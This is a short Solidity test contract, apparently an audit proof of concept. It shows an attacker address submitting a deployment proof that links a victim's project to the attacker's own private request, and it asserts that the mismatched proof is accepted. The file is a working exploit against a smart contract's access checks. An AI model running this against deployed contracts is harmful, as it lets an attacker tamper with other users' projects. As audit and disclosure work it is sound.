// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_23_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 projectA = keccak256("projectA");
        vm.prank(attacker);
        bytes32 requestA = blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectA, "proposalA", attacker, "urlA"
        );

        bytes32 projectB = keccak256("projectB");
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(projectB, "proposalB", "urlB");

        bytes memory data = abi.encodeWithSignature(
            "submitProofOfDeployment(bytes32,bytes32,string)",
            projectB,
            requestA,
            "proof"
        );
        vm.prank(attacker);
        bool ok = _bypass("mismatchedProjectProof", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(blueprint.getDeploymentProof(requestA), "proof", "proof not stored");
    }
}
